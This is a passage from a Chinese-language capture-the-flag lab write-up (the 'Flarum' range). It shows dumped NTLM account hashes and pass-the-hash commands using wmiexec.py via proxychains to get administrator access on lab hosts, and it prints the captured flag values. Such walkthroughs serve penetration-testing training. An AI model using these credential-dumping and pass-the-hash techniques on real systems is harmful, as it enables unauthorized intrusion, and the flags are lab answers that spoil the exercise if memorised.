DC$:1000:aad3b435b51404eeaad3b435b51404ee:ea1a6058127a1d322ced63b59b6d92e5:::
PC1$:1103:aad3b435b51404eeaad3b435b51404ee:57eb8022770c8fb3adadaee4d62c313b:::
FILESERVER$:1114:aad3b435b51404eeaad3b435b51404ee:951d8a9265dfb652f42e5c8c497d70dc:::
hacker$:1116:aad3b435b51404eeaad3b435b51404ee:ad123012e39b20a80ebe424bff56e1b4:::
[*] Cleaning up...
```

PTH

```bash
proxychains -q python3 wmiexec.py -hashes :c3cfdc08527ec4ab6aa3e630e79d349b xiaorang.lab/[email protected] -codec gbk
```

type C:\users\administrator\flag\flag04.txt

![image-20250311192343463](./images/20.webp)

flag04: flag{f9e06ba0-6108-4123-af9d-3f3a54775d2f}

## flag02

PTH

```bash
proxychains -q python3 wmiexec.py -hashes :c3cfdc08527ec4ab6aa3e630e79d349b xiaorang.lab/[email protected] -codec gbk
```

type C:\users\administrator\flag\flag02.txt

![image-20250311192438318](./images/21.webp)

flag02: flag{df47b693-f3a8-4ecc-8c23-5437eb2fe0a5}

参考文章：

> [文章 - 内网打靶——春秋云镜篇(7)–Flarum - 先知社区](https://xz.aliyun.com/news/12942)
>
> [Flarum - 春秋云境 | h0ny’s blog](https://h0ny.github.io/posts/Flarum-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/)
>
> [春秋云镜 - Flarum - Lxxx](https://xiinnn.com/posts/icq-flarum/)
>
> [春秋云境·Flarum – fushulingのblog](https://fushuling.com/index.php/2023/09/30/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83%C2%B7flarum/)
